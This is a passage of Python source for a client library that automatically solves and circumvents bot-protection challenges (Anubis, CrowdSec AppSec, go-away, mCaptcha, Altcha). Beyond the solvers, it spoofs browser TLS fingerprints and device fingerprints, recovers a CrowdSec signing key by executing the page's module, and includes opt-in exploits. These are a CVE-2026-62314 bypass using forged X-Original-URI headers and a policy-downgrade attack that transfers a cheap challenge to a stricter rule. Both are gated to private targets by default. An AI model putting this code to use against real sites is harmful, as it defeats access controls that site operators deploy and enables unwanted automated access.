            path.parent.mkdir(parents=True, exist_ok=True)
            tmp = path.with_suffix(".json.tmp")
            tmp.write_text(json.dumps(self._applied_backends, indent=1, sort_keys=True))
            tmp.replace(path)
        except OSError:
            pass

    def set_backend(self, algorithm: str, backend: str, save: bool = True) -> str:
        alg = self._canonical_algorithm(algorithm)
        if alg not in self._BACKEND_ALGORITHMS:
            raise ValueError(f"unknown algorithm {algorithm!r}")
        backend = (backend or "auto").strip() or "auto"
        self._native.set_preferred_backend(alg, backend)
        if backend == "auto":
            self._applied_backends.pop(alg, None)
        else:
            self._applied_backends[alg] = backend
        if save:
            self._save_backends()
        return backend

    def get_backend(self, algorithm: str) -> str:
        alg = self._canonical_algorithm(algorithm)
        if alg not in self._BACKEND_ALGORITHMS:
            raise ValueError(f"unknown algorithm {algorithm!r}")
        return self._native.get_preferred_backend(alg)

    def get_backends(self) -> dict[str, str]:
        return {alg: self.get_backend(alg) for alg in self._BACKEND_ALGORITHMS}

    def benchmark_backends(self, algorithm: str | None = None,
                           budget_ms: float = 4000.0) -> dict:
        """Measure every backend; does not change the selection."""
        if algorithm is None:
            return self._native.benchmark_all(budget_ms)
        return self._native.benchmark_algorithm(algorithm, budget_ms)

    def autotune_backends(self, budget_ms: float = 4000.0) -> dict:
        """Measure every backend and select the fastest per algorithm."""
        result = self._native.autotune_all(budget_ms)
        for item in result.get("backends", []):
            alg = self._canonical_algorithm(str(item.get("algorithm", "")))
            fastest = item.get("fastest")
            if alg in self._BACKEND_ALGORITHMS and fastest and fastest != "none":
                self._applied_backends[alg] = str(fastest)
        self._save_backends()
        return result

    # -- provider detection ----------------------------------------------
    def detect_provider_mask(self, body: str | bytes) -> int:
        """Bitmask: ANUBIS_PROVIDER_ANUBIS and/or ANUBIS_PROVIDER_CROWDSEC."""
        return self._native.detect_provider_mask(body)

    def detect_provider(self, body: str | bytes) -> str:
        """'anubis', 'crowdsec', 'goaway', a combination, or 'unknown'."""
        return self._native.provider_name(self._native.detect_provider_mask(body))

    # -- go-away js-pow-sha256 -------------------------------------------
    def goaway_pow(self, challenge_hex: str, difficulty: int,
                   threads: int | None = None,
                   budget_ms: float | None = None) -> tuple[str, float]:
        """Return the go-away verify token (<challenge>||<8-byte nonce> hex)."""
        return self._native.goaway_pow(
            challenge_hex,
            int(difficulty),
            self.threads if threads is None else int(threads),
            self.budget_ms if budget_ms is None else float(budget_ms),
        )

    def goaway_verify(self, challenge_hex: str, token_hex: str, difficulty: int) -> bool:
        return self._native.goaway_verify(challenge_hex, token_hex, difficulty)

    # -- mCaptcha SHA-256 PoW --------------------------------------------
    def mcaptcha_pow(self, salt: str, string: str, difficulty_factor: int,
                     threads: int | None = None,
                     budget_ms: float | None = None) -> tuple[int, str, float]:
        """Mine one mCaptcha config; returns (nonce, decimal score, ms).

        ``difficulty_factor`` is a rate, not a bit count: factor 5000 means
        roughly one pass in 5000. The server's config is single use.
        """
        return self._native.mcaptcha_pow(
            salt,
            string,
            int(difficulty_factor),
            self.threads if threads is None else int(threads),
            self.budget_ms if budget_ms is None else float(budget_ms),
        )

    def mcaptcha_verify(self, salt: str, string: str, nonce: int, result: str,
                        difficulty_factor: int) -> bool:
        return self._native.mcaptcha_verify(
            salt, string, int(nonce), result, int(difficulty_factor)
        )

    # -- Altcha PoW ------------------------------------------------------
    def altcha_solve(self, nonce_hex: str, salt_hex: str, cost: int,
                     key_length: int, key_prefix: str,
                     string_counter: bool = False,
                     threads: int | None = None,
                     budget_ms: float | None = None,
                     algorithm: int = 256, kdf: int = 0) -> tuple[int, str, float]:
        """Mine the key for a key prefix.

        ``algorithm`` is 256, 384 or 512 (the digest size in bits); ``kdf`` is
        ALTCHA_KDF_SHA (0) or ALTCHA_KDF_PBKDF2 (1).
        Returns ``(counter, derived_key_hex, elapsed_ms)``. Use
        :class:`AltchaChallenge` to parse the server's JSON and
        :class:`AltchaSolution` to build the submitted payload.
        """
        return self._native.altcha_solve(
            nonce_hex,
            salt_hex,
            int(cost),
            int(key_length),
            key_prefix,
            bool(string_counter),
            self.threads if threads is None else int(threads),
            self.budget_ms if budget_ms is None else float(budget_ms),
            int(algorithm), int(kdf),
        )

    def altcha_derive(self, nonce_hex: str, salt_hex: str, cost: int,
                      key_length: int, counter: int,
                      string_counter: bool = False,
                      algorithm: int = 256, kdf: int = 0) -> str:
        return self._native.altcha_derive(
            nonce_hex, salt_hex, int(cost), int(key_length), int(counter),
            bool(string_counter), int(algorithm), int(kdf),
        )

    def altcha_verify(self, nonce_hex: str, salt_hex: str, cost: int,
                      key_length: int, key_prefix: str, counter: int,
                      key_hex: str | None = None,
                      string_counter: bool = False,
                      algorithm: int = 256, kdf: int = 0) -> bool:
        return self._native.altcha_verify(
            nonce_hex, salt_hex, int(cost), int(key_length), key_prefix,
            int(counter), key_hex, bool(string_counter), int(algorithm),
            int(kdf),
        )

    # -- MikuDOM ---------------------------------------------------------
    @property
    def mikudom(self) -> bool:
        """True when this .so carries the fpscanner environment model."""
        return self._native._has_mikudom

    def mikudom_profiles(self) -> list[str]:
        return self._native.mikudom_profiles()

    def mikudom_fingerprint(self, profile: str = MIKUDOM_DEFAULT_PROFILE,
                            url: str = "/", nonce: str | None = None) -> str:
        """The JSON fpscanner would emit for the modelled device."""
        return self._native.mikudom_fingerprint(profile, url, nonce)

    # -- CrowdSec AppSec challenge ---------------------------------------
    @property
    def crowdsec_js(self) -> bool:
        """True when this .so can run the module and recover K_epoch."""
        return self._native.crowdsec_js_available()

    def crowdsec_pow(self, salt: str, difficulty: int, threads: int | None = None,
                     budget_ms: float | None = None) -> tuple[str, str, float]:
        """Mine sha256(salt||base36(nonce)) with `difficulty` zero bits."""
        return self._native.crowdsec_pow(
            salt,
            int(difficulty),
            self.threads if threads is None else int(threads),
            self.budget_ms if budget_ms is None else float(budget_ms),
        )

    def crowdsec_verify(self, salt: str, nonce: str, difficulty: int) -> bool:
        return self._native.crowdsec_verify(salt, nonce, difficulty)

    def crowdsec_key(self, module_js: str, timeout_ms: float = 3000.0) -> tuple[str, int]:
        """Recover {K_epoch, epoch} by running the page's module in QuickJS."""
        return self._native.crowdsec_key(module_js, timeout_ms)

    def crowdsec_submit(self, key_hex: str, r: str, ts: str, nonce: str,
                        fingerprint_json: str) -> tuple[str, str]:
        """Build the `f` and `sig` form fields for the submit POST."""
        return self._native.crowdsec_submit(
            key_hex, r, ts, str(nonce), fingerprint_json
        )

    # -- introspection ----------------------------------------------------
    @property
    def version(self) -> str:
        return self._native.version

    def easter(self) -> str | None:
        """What the chip answers to a probe of BAR0 0x0FC, or None."""
        return self._native.easter()

    def backends(self) -> list[str]:
        """Backends usable right now, best first ("cpu" is always last)."""
        return self._native.backends_available()

    def backends_compiled(self) -> list[str]:
        """All backends compiled into this .so, usable here or not."""
        return self._native.backends_compiled()

    def force_nvidia_boost_max(self) -> int:
        """Pin every NVIDIA GPU at its max SM clock (root). 0 = locked."""
        return self._native.force_nvidia_boost_max()

    def nvidia_clock_mhz(self) -> int:
        """Current SM clock of the first NVIDIA GPU, or -1."""
        return self._native.nvidia_clock_mhz()

    def nvidia_boost_info(self) -> str:
        """What the last force_nvidia_boost_max() call did."""
        return self._native.nvidia_boost_info()

    def backend_report(self) -> str:
        """Human table of every backend, compiled or not, available or not."""
        compiled = set(self.backends_compiled())
        available = set(self.backends())
        if not compiled:
            return "this .so predates the backend inventory"
        lines = [f"libanubis_solver {self.version}"]
        for name in BACKEND_ORDER:
            lines.append(
                f"  {name:<10} compiled={'yes' if name in compiled else 'no':<3}"
                f" available={'yes' if name in available else 'no'}"
            )
        gpu = self.gpu
        if gpu:
            lines.append(f"  active    {gpu}")
        return "\n".join(lines)

    @property
    def tpu(self) -> str | None:
        """TPU description ("TPU: PJRT x.y, N devices"), or None."""
        return self._native.tpu_info()

    @property
    def gpu(self) -> str | None:
        """Name of the Vulkan device in use, or None when GPU is unavailable."""
        return self._native.gpu_info()

    @property
    def affinity(self) -> str:
        """CPU affinity in effect, e.g. ``pcores:0,2,4,6 (4 physical)``."""
        return self._native.affinity_info()

    @property
    def batch_width(self) -> int:
        """SHA-256 batch width: 16 (AVX-512), 8 (AVX2) or 0 (scalar)."""
        return self._native.batch_width()

    def supported(self, algorithm: str) -> bool:
        return algorithm in self.ALGORITHMS

    # -- meatrider: the header and the price ladder -----------------------
    # The tier's own helpers, so a caller does not have to reach for _native.
    def meatrider_header(self, challenge_hex: str, difficulty: int, nonce: int) -> str:
        """The 80-byte Bitcoin block header behind a proof, as 160 hex chars."""
        return self._native.meatrider_header(challenge_hex, difficulty, nonce)

    def meatrider_bits(self, difficulty: int) -> int:
        """nBits for the exact target 2^(256-difficulty)."""
        return self._native.meatrider_bits(difficulty)

    def meatrider_price_usd(self, difficulty: int, usd_per_th_day: float = 0.0) -> float:
        """What an Antminer S21 Pro earns doing 2^difficulty hashes, in USD.

        A label on the work, not a payment: nothing in this library moves money.
        """
        return self._native.meatrider_price_usd(difficulty, usd_per_th_day)

    def meatrider_asic_seconds(self, difficulty: int, hashrate: float = 0.0) -> float:
        """How long an ASIC needs for that rung (234 TH/s unless told otherwise)."""
        return self._native.meatrider_asic_seconds(difficulty, hashrate)

    def meatrider_tier(self, difficulty: int) -> str | None:
        """The rung's name: spark, nano, microbit, dust, suspicious, asic, ..."""
        return self._native.meatrider_tier(difficulty)

    def meatrider_difficulty_for_usd(self, usd: float,
                                     usd_per_th_day: float = 0.0) -> int:
        """The first difficulty whose price reaches `usd`."""
        return self._native.meatrider_difficulty_for_usd(usd, usd_per_th_day)

    def active_kernel(self) -> str:
        """Which kernel answered the last solve (avx512/avx2/cpu/cuda/hashx...)."""
        return self._native.active_kernel()

    def gpu_power_state(self) -> dict:
        """The Intel GPU's clock state, and whether the boost pin is held."""
        return self._native.gpu_power_state()

    def gpu_boost(self, enable: bool = True) -> int:
        """Pin the GPU clock floor at boost (needs write access to sysfs)."""
        return self._native.gpu_boost(enable)

    def gpu_freq_mhz(self) -> int:
        """The Intel GPU clock right now."""
        return self._native.gpu_freq_mhz()

    # -- core -------------------------------------------------------------
    def solve_bits(
        self,
        challenge_hex: str,
        difficulty: int,
        threads: int | None = None,
        budget_ms: float | None = None,
    ) -> tuple[int, str, float]:
        """Solve a `sha256` challenge (leading zero bits) and return nonce, digest, ms.

        This is the public spelling of the native `anubis_solve_bits` entry
        point: useful for fixed test vectors where there is no full
        AnubisChallenge payload to pass to `solve()`.
        """
        return self._native.solve_bits(
            challenge_hex,
            int(difficulty),
            self.threads if threads is None else int(threads),
            self.budget_ms if budget_ms is None else float(budget_ms),
        )

    def solve(self, challenge: AnubisChallenge | dict) -> Solution:
        if isinstance(challenge, dict):
            challenge = AnubisChallenge.from_payload(challenge)

        algorithm = challenge.algorithm
        difficulty = int(challenge.difficulty)

        if algorithm in ("fast", "slow"):
            nonce, response, elapsed = self._native.solve_nibbles(
                challenge.random_data, difficulty, self.threads, self.budget_ms
            )
        elif algorithm in ("sha256", "wasm-sha256"):
            nonce, response, elapsed = self._native.solve_bits(
                challenge.random_data, difficulty, self.threads, self.budget_ms
            )
        elif algorithm == "argon2id":
            nonce, response, elapsed = self._native.solve_argon2id(
                challenge.random_data, difficulty, self.threads, self.budget_ms
            )
        elif algorithm == "hashx":
            nonce, response, elapsed = self._native.solve_hashx(
                challenge.random_data, difficulty, self.threads, self.budget_ms
            )
        elif algorithm == "meatrider":
            nonce, response, elapsed = self._native.solve_meatrider(
                challenge.random_data, difficulty, self.threads, self.budget_ms
            )
        elif algorithm == "tensor":
            nonce, response, elapsed = self._native.solve_tensor(
                challenge.random_data, difficulty, self.threads, self.budget_ms
            )
        elif algorithm == "tensor-v":
            return self.solve_tensor_v(challenge)
        elif algorithm == "metarefresh":
            # No proof of work: the server checks elapsedTime against
            # difficulty * 800 ms. The client performs the wait.
            return Solution(
                nonce=0,
                response="",
                elapsed_ms=0.0,
                algorithm=algorithm,
                difficulty=difficulty,
                wait_ms=difficulty * 800.0 + 200.0,
            )
        elif algorithm == "preact":
            # Echo SHA-256(randomData) as `result=` after a server-side
            # delay of difficulty * 100 ms.
            response = self.sha256_hex(challenge.random_data.encode("utf-8"))
            return Solution(
                nonce=0,
                response=response,
                elapsed_ms=0.0,
                algorithm=algorithm,
                difficulty=difficulty,
                wait_ms=difficulty * 100.0 + 100.0,
            )
        else:
            raise UnsupportedAlgorithm(f"unknown challenge algorithm {algorithm!r}")

        return Solution(
            nonce=nonce,
            response=response,
            elapsed_ms=elapsed,
            algorithm=algorithm,
            difficulty=difficulty,
        )

    def solve_tensor_v(self, challenge: AnubisChallenge) -> Solution:
        """The commitment half of `tensor-v`.

        The response is the Merkle root of C. The sample is server-chosen and
        arrives in the pass-challenge JSON, so the HTTP client completes the
        audit; a bare `Solution` cannot be verified on its own.
        """
        root, elapsed = self._native.tensor_v_root(
            challenge.random_data, int(challenge.difficulty)
        )
        return Solution(
            nonce=0,
            response=root,
            elapsed_ms=elapsed,
            algorithm="tensor-v",
            difficulty=int(challenge.difficulty),
        )

    def tensor_v_witness(
        self, challenge: AnubisChallenge, blocks: list[int], positions: list[int]
    ) -> str:
        return self._native.tensor_v_witness(
            challenge.random_data, int(challenge.difficulty), blocks, positions
        )

    # -- verification helpers --------------------------------------------
    def verify(self, challenge: AnubisChallenge, nonce: int) -> bool:
        if challenge.algorithm in ("fast", "slow"):
            ok, _ = self._native.verify_nibbles(
                challenge.random_data, nonce, challenge.difficulty
            )
        elif challenge.algorithm in ("sha256", "wasm-sha256"):
            ok, _ = self._native.verify_bits(
                challenge.random_data, nonce, challenge.difficulty
            )
        elif challenge.algorithm == "argon2id":
            ok, _ = self._native.verify_argon2id(
                challenge.random_data, nonce, challenge.difficulty
            )
        elif challenge.algorithm == "hashx":
            ok, _ = self._native.verify_hashx(
                challenge.random_data, nonce, challenge.difficulty
            )
        elif challenge.algorithm == "meatrider":
            ok, _ = self._native.verify_meatrider(
                challenge.random_data, nonce, challenge.difficulty
            )
        elif challenge.algorithm == "tensor":
            ok, _ = self._native.verify_tensor(
                challenge.random_data, nonce, challenge.difficulty
            )
        else:
            raise UnsupportedAlgorithm(challenge.algorithm)
        return ok

    def sha256_hex(self, data: bytes) -> str:
        return self._native.sha256_hex(data)


# ---------------------------------------------------------------------------
# HTTP client
# ---------------------------------------------------------------------------

CHALLENGE_PATH = "/.within.website/x/cmd/anubis/api/pass-challenge"
AUDIT_PATH = "/.within.website/x/cmd/anubis/api/audit-tensor"
MAKE_CHALLENGE_PATH = "/.within.website/x/cmd/anubis/api/make-challenge"
CHECK_PATH = "/.within.website/x/cmd/anubis/api/check"
CSS_LOAD_PATH = "/.within.website/x/cmd/anubis/ext/css-load"

# CVE-2026-62314: paths covered by the shipped
# (data)/common/keep-internet-working.yaml ALLOW rules.
CVE_62314_PROBE_PATHS = (
    "/.well-known/security.txt",
    "/robots.txt",
    "/favicon.ico",
    "/sitemap.xml",
)


def make_session(
    impersonate: str | None = None, **kwargs: Any
) -> Any:
    """Create an HTTP session.

    With ``impersonate=None`` this is a plain :class:`requests.Session`.
    With a browser name (``"chrome"``, ``"firefox"``, ``"safari"``, …) it is a
    ``curl_cffi.requests.Session`` that presents that browser's TLS/HTTP2
    fingerprint (and default headers) — useful against Anubis deployments that
    weigh JA3/JA4H or User-Agent consistency.
    """
    if impersonate is None:
        return requests.Session(**kwargs)

    if not HAVE_CURL_CFFI:
        raise SolverError(
            "curl_cffi is not installed; run `pip install curl_cffi`"
        )
    return CurlCffiSession(impersonate=impersonate, **kwargs)


def raw_http_request(
    url: str,
    header_pairs: list[tuple[str, str]],
    *,
    method: str = "GET",
    timeout: float = 30.0,
) -> tuple[int, list[tuple[str, str]], str]:
    """Send one HTTP request with exact, possibly repeated header lines.

    ``requests`` collapses repeated headers in its dict interface; the
    duplicate-User-Agent probe needs two literal ``User-Agent`` lines. Returns
    ``(status, headers_as_pairs, body_text)``. Cookies are not managed here.
    """
    parts = urlsplit(url)
    if parts.scheme not in ("http", "https") or not parts.hostname:
        raise ValueError(f"not an HTTP(S) URL: {url!r}")
    port = parts.port or (443 if parts.scheme == "https" else 80)
    target = parts.path or "/"
    if parts.query:
        target += "?" + parts.query
    if parts.scheme == "https":
        conn: http.client.HTTPConnection = http.client.HTTPSConnection(
            parts.hostname,
            port,
            timeout=timeout,
            context=ssl.create_default_context(),
        )
    else:
        conn = http.client.HTTPConnection(parts.hostname, port, timeout=timeout)
    try:
        conn.putrequest(method, target, skip_host=True, skip_accept_encoding=True)
        names = {k.lower() for k, _ in header_pairs}
        if "host" not in names:
            conn.putheader("Host", parts.netloc)
        if "accept-encoding" not in names:
            conn.putheader("Accept-Encoding", "identity")
        for name, value in header_pairs:
            conn.putheader(name, value)
        conn.endheaders()
        resp = conn.getresponse()
        body = resp.read()
        return (
            resp.status,
            [(k, v) for k, v in resp.getheaders()],
            body.decode("utf-8", errors="replace"),
        )
    finally:
        conn.close()


class AnubisClient:
    """A requests-compatible session that transparently solves Anubis challenges.

    Parameters
    ----------
    base_url:
        Origin of the Anubis-protected site, e.g. ``http://127.0.0.1:8923``.
    solver:
        Optional pre-built :class:`AnubisSolver`.
    session:
        Optional ``requests.Session`` (cookies are kept there).
    max_attempts:
        How many challenge/response rounds to allow before giving up.
    """

    def __init__(
        self,
        base_url: str = "http://127.0.0.1:8923",
        *,
        solver: AnubisSolver | None = None,
        session: requests.Session | None = None,
        user_agent: str = "anubis-c-solver/1.0 (+python-ctypes)",
        timeout: float = 30.0,
        max_attempts: int = 4,
        lib_path: str | os.PathLike | None = None,
        threads: int | None = None,
        use_cve: bool = False,
        cve_paths: tuple[str, ...] = CVE_62314_PROBE_PATHS,
        impersonate: str | None = None,
        allow_remote_cve: bool = False,
        x_real_ip: str | None = "127.0.0.1",
        use_downgrade: bool = False,
        allow_remote_downgrade: bool = False,
        use_probes: bool = False,
        allow_remote_probes: bool = False,
        check_path: str = CHECK_PATH,
        verify_gpu: bool = True,
        verify_tpu: bool | None = None,
    ) -> None:
        self.base_url = base_url.rstrip("/")
        if session is not None and impersonate is not None:
            raise ValueError("pass either session= or impersonate=, not both")
        if session is not None:
            self.session = session
        else:
            self.session = make_session(impersonate)
        if impersonate is None or session is not None:
            # curl_cffi profiles bring their own browser User-Agent; do not
            # override it (a spoofed TLS fingerprint with a non-browser UA is
            # exactly what JA3/JA4H-based rules look for).
            self.session.headers.setdefault("User-Agent", user_agent)
        # Anubis before ~1.20 refuses requests without X-Real-IP (it is meant
        # to run behind a reverse proxy that sets it). Newer versions derive
        # it from the connection when -use-remote-address is set.
        if x_real_ip is not None:
            self.session.headers.setdefault("X-Real-IP", str(x_real_ip))
        self.timeout = timeout
        self.max_attempts = max_attempts
        self.solver = solver or AnubisSolver(
            lib_path=lib_path, threads=threads, verify_gpu=verify_gpu,
            verify_tpu=verify_tpu,
        )
        self.solutions: list[Solution] = []
        self.use_cve = use_cve
        self.cve_paths = cve_paths
        self.allow_remote_cve = allow_remote_cve
        self.cve_bypasses = 0
        self.x_real_ip = x_real_ip
        self.use_downgrade = use_downgrade
        self.allow_remote_downgrade = allow_remote_downgrade
        self.use_probes = use_probes
        self.allow_remote_probes = allow_remote_probes
        self.check_path = check_path
        self._target_ok: dict[str, bool] = {}

    def close(self) -> None:
        """Release the underlying HTTP session."""
        close = getattr(self.session, "close", None)
        if callable(close):
            close()

    def __enter__(self) -> AnubisClient:
        return self

    def __exit__(self, *exc_info: object) -> bool:
        self.close()
        return False

    # -- helpers ----------------------------------------------------------
    def _abs(self, url: str) -> str:
        if url.startswith(("http://", "https://")):
            return url
        return self.base_url + ("" if url.startswith("/") else "/") + url

    def _is_challenge(self, resp: requests.Response, text: str | None = None) -> bool:
        """True for both modern pages (embedded JSON) and pre-1.17 pages.

        Before v1.17 the challenge is not embedded in the page; the browser
        POSTs ``make-challenge`` instead. Those pages are recognized by the
        assets they load.
        """
        ctype = resp.headers.get("Content-Type", "")
        if text is None:
            text = resp.text
        if "html" not in ctype and "html" not in text[:200].lower():
            return False
        if 'id="anubis_challenge"' in text:
            return True
        if resp.status_code in (200, 401, 403) and "anubis" in text:
            return (
                "/.within.website/x/cmd/anubis/static/js/main.mjs" in text
                or 'id="anubis_version"' in text
            )
        return False

    def _legacy_challenge(self) -> AnubisChallenge | None:
        """Old protocol: POST make-challenge to obtain {challenge, rules}."""
        try:
            resp = self.session.post(
                self._abs(MAKE_CHALLENGE_PATH), timeout=self.timeout
            )
            payload = resp.json()
        except (*REQUEST_ERRORS, ValueError):
            return None

        if not isinstance(payload, dict) or "challenge" not in payload:
            return None

        rules = payload.get("rules")
        if isinstance(rules, dict):
            algorithm = rules.get("algorithm") or "fast"
            difficulty = int(rules.get("difficulty") or 0)
        else:
            algorithm = payload.get("algorithm") or "fast"
            difficulty = int(payload.get("difficulty") or 0)

        return AnubisChallenge(
            id="",
            random_data=str(payload["challenge"]),
            algorithm=algorithm,
            difficulty=difficulty,
        )

    def _target_allowed(self, cache_key: str, allow_remote: bool) -> bool:
        """Only loopback/private targets unless the caller opted in."""
        if allow_remote:
            return True
        if cache_key in self._target_ok:
            return self._target_ok[cache_key]
        parsed = urlsplit(self.base_url)
        host = parsed.hostname
        if host is None and "://" not in self.base_url:
            host = urlsplit("//" + self.base_url).hostname
        host = (host or "").strip("[]")
        ok = False
        try:
            for info in socket.getaddrinfo(host, None):
                addr = ipaddress.ip_address(info[4][0])
                if addr.is_loopback or addr.is_private:
                    ok = True
                    break
        except (OSError, ValueError):
            ok = False
        self._target_ok[cache_key] = ok
        return ok

    def _cve_target_allowed(self) -> bool:
        return self._target_allowed("cve", self.allow_remote_cve)

    def _require_opt_in_target(
        self, feature: str, enabled: bool, allow_remote: bool
    ) -> None:
        if not enabled:
            raise SolverError(
                f"{feature} is an opt-in policy-evasion probe; enable it with "
                f"use_*=True (or the matching CLI flag) and only use it on "
                "systems you are authorized to test"
            )
        if not self._target_allowed(feature, allow_remote):
            raise SolverError(
                f"{feature} is restricted to loopback/private targets; "
                "pass the matching allow_remote_*=True flag to override"
            )

    def _is_challenge_parts(self, status: int, ctype: str, text: str) -> bool:
        if "html" not in ctype.lower() and "html" not in text[:200].lower():
            return False
        if 'id="anubis_challenge"' in text:
            return True
        if status in (200, 401, 403) and "anubis" in text:
            return (
                "/.within.website/x/cmd/anubis/static/js/main.mjs" in text
                or 'id="anubis_version"' in text
            )
        return False

    def _auth_cookie_claims(self, resp: Any | None = None) -> dict:
        """Decode the Anubis clearance JWT from the session/response cookies."""
        candidates: list[tuple[str, str]] = []
        try:
            for c in self.session.cookies:
                candidates.append((c.name, c.value))
        except AttributeError:
            pass
        if resp is not None:
            try:
                for c in resp.cookies:
                    candidates.append((c.name, c.value))
            except AttributeError:
                pass
        for name, value in candidates:
            low = name.lower()
            if "anubis-auth" in low or (
                "auth" in low and "verification" not in low
            ):
                try:
                    return decode_jwt_payload(value)
                except ValueError:
                    continue
        return {}

    def _run_extensions(self, challenge: AnubisChallenge) -> None:
        """Satisfy challenge extensions the page/rule requires."""
        for name in challenge.extensions:
            if name == "css-load":
                if not challenge.id:
                    raise ChallengeError(
                        "css-load extension requires a challenge id"
                    )
                url = self._abs(
                    f"{CSS_LOAD_PATH}/{quote(challenge.id, safe='')}"
                )
                try:
                    resp = self.session.get(url, timeout=self.timeout)
                except REQUEST_ERRORS as exc:
                    raise ChallengeError(
                        f"css-load preflight failed: {exc}"
                    ) from exc
                if resp.status_code >= 400:
                    raise ChallengeError(
                        f"css-load preflight rejected ({resp.status_code})"
                    )
            else:
                warnings.warn(
                    f"unknown Anubis challenge extension {name!r}; not performed",
                    stacklevel=3,
                )

    def _pass_params(
        self,
        challenge: AnubisChallenge,
        solution: Solution,
        redir: str,
        elapsed_ms: float | None = None,
    ) -> dict:
        if challenge.algorithm == "metarefresh":
            elapsed = (
                solution.wait_ms if elapsed_ms is None else elapsed_ms
            )
            params = {
                "challenge": challenge.random_data,
                "redir": redir,
                "elapsedTime": f"{elapsed:.0f}",
            }
        elif challenge.algorithm == "preact":
            elapsed = (
                solution.wait_ms if elapsed_ms is None else elapsed_ms
            )
            params = {
                "result": solution.response,
                "redir": redir,
                "elapsedTime": f"{elapsed:.0f}",
            }
        else:
            elapsed = (
                solution.elapsed_ms if elapsed_ms is None else elapsed_ms
            )
            params = {
                "response": solution.response,
                "nonce": str(solution.nonce),
                "redir": redir,
                "elapsedTime": f"{elapsed:.3f}",
            }
        if challenge.id:
            params["id"] = challenge.id
        return params

    def _try_cve_bypass(self, url: str, **kwargs: Any) -> requests.Response | None:
        """CVE-2026-62314: match a shipped ALLOW rule via X-Original-URI.

        This is an exploit of a known vulnerability, not part of the Anubis
        protocol. Only used after the server has already answered with a
        challenge page, and only against loopback/private targets unless the
        caller passed allow_remote_cve=True.
        """
        if not self._cve_target_allowed():
            return None
        extra = kwargs.pop("headers", None) or {}
        for probe in self.cve_paths:
            headers = {**extra, "X-Original-URI": probe}
            try:
                resp = self.session.get(url, headers=headers, **kwargs)
            except REQUEST_ERRORS:
                return None
            if resp.status_code < 400 and not self._is_challenge(resp):
                warnings.warn(
                    "CVE-2026-62314 bypass used against "
                    f"{self.base_url!r}; only do this against systems you are "
                    "authorized to test",
                    stacklevel=3,
                )
                return resp
        return None

    def _solve_and_pass(self, url: str, challenge: AnubisChallenge) -> Solution:
        solution = self.solver.solve(challenge)
        self.solutions.append(solution)

        if challenge.algorithm == "tensor-v":
            # Step 1: send the root, receive the sample. The gate returns JSON.
            params = {"response": solution.response, "nonce": "0", "redir": url}
            if challenge.id:
                params["id"] = challenge.id
            probe = self.session.get(
                self._abs(CHALLENGE_PATH), params=params, timeout=self.timeout,
                allow_redirects=False,
            )
            try:
                audit = probe.json()["audit"]
                blocks = audit["blocks"]
                positions = audit["positions"]
            except (ValueError, KeyError, TypeError) as exc:
                raise ChallengeError(
                    "the gate did not return a tensor-v sample; is it a "
                    "tensor-v challenge on a gate that supports the audit endpoint?"
                ) from exc

            # Step 2: open the sampled blocks. The cookie is set on this response.
            witness = self.solver.tensor_v_witness(challenge, blocks, positions)
            body = {"root": solution.response, "audit": witness, "redir": url}
            if challenge.id:
                body["id"] = challenge.id
            done = self.session.post(
                self._abs(AUDIT_PATH), json=body, timeout=self.timeout,
                allow_redirects=False,
            )
            if done.status_code != 200:
                raise ChallengeError(
                    f"tensor-v audit was rejected ({done.status_code}): "
                    f"{done.text[:200]}"
                )
            return solution

        # The css-load extension must be fetched before pass-challenge. Do it
        # before the time-based wait so the elapsedTime includes it.
        self._run_extensions(challenge)
        if solution.wait_ms > 0:
            time.sleep(solution.wait_ms / 1000.0)
        params = self._pass_params(challenge, solution, url)

        # Do not follow the 302 here: the auth cookie is set on this response,
        # and re-requesting the original URL gives us the body.
        self.session.get(
            self._abs(CHALLENGE_PATH),
            params=params,
            timeout=self.timeout,
            allow_redirects=False,
        )
        return solution

    # -- opt-in policy-evasion features -----------------------------------
    def try_transfer_downgrade(
        self,
        source_path: str,
        target_path: str,
        *,
        target_difficulty: int | None = None,
        wait_ms: float | None = None,
        headers: dict | None = None,
    ) -> TransferDowngradeResult:
        """Opt-in: redeem a cheap challenge against a different policy rule.

        Anubis v1.29.x commit 30a361ca validates a stored challenge with the
        method/extensions it was issued under, but mints the clearance JWT
        under the target rule's hash. This issues a challenge from
        ``source_path`` (typically a cheap ``metarefresh`` rule), waits, and
        submits ``pass-challenge`` with ``redir=target_path``.
        """
        self._require_opt_in_target(
            "downgrade", self.use_downgrade, self.allow_remote_downgrade
        )
        source_url = self._abs(source_path)
        target = target_path
        result = TransferDowngradeResult(
            accepted=False, target=target, source=source_path
        )
        try:
            src = self.session.get(
                source_url, headers=headers, timeout=self.timeout
            )
        except REQUEST_ERRORS as exc:
            result.detail = f"source request failed: {exc}"
            return result
        challenge = parse_challenge(src.text)
        if challenge is None:
            result.status = src.status_code
            result.detail = "source path did not serve an Anubis challenge"
            return result
        result.issued_algorithm = challenge.algorithm
        result.issued_difficulty = challenge.difficulty
        result.issued_extensions = list(challenge.extensions)
        try:
            solution = self.solver.solve(challenge)
        except (ChallengeError, SolverError) as exc:
            result.detail = f"cannot solve source challenge: {exc}"
            return result
        self.solutions.append(solution)
        try:
            self._run_extensions(challenge)
        except ChallengeError as exc:
            result.detail = str(exc)
            return result

        if wait_ms is not None:
            wait = max(0.0, float(wait_ms))
        elif challenge.algorithm == "metarefresh":
            target_diff = max(
                challenge.difficulty,
                int(target_difficulty)
                if target_difficulty is not None
                else challenge.difficulty,
            )
            wait = target_diff * 800.0 + 200.0
        elif challenge.algorithm == "preact":
            target_diff = max(
                challenge.difficulty,
                int(target_difficulty)
                if target_difficulty is not None
                else challenge.difficulty,
            )
            wait = target_diff * 100.0 + 100.0
        else:
            wait = solution.wait_ms
        if wait > 0:
            time.sleep(wait / 1000.0)
        result.waited_ms = wait

        params = self._pass_params(
            challenge, solution, target, elapsed_ms=wait
        )
        try:
            pass_resp = self.session.get(
                self._abs(CHALLENGE_PATH),
                params=params,
                timeout=self.timeout,
                allow_redirects=False,
            )
        except REQUEST_ERRORS as exc:
            result.detail = f"pass-challenge request failed: {exc}"
            return result
        result.status = pass_resp.status_code
        claims = self._auth_cookie_claims(pass_resp)
        if claims:
            result.policy_rule = str(claims.get("policyRule", ""))
            result.method = str(claims.get("method", ""))
            result.action = str(claims.get("action", ""))
        accepted = pass_resp.status_code in (200, 201, 203, 204, 302, 303)
        if accepted and self._is_challenge(pass_resp, pass_resp.text):
            accepted = False
        result.accepted = accepted
        if accepted:
            result.detail = "challenge transferred across policy rules"
        else:
            result.detail = (
                f"target rejected the transferred challenge "
                f"(HTTP {pass_resp.status_code})"
            )
        return result

    def probe_subrequest_spoof(
        self,
        real_uri: str,
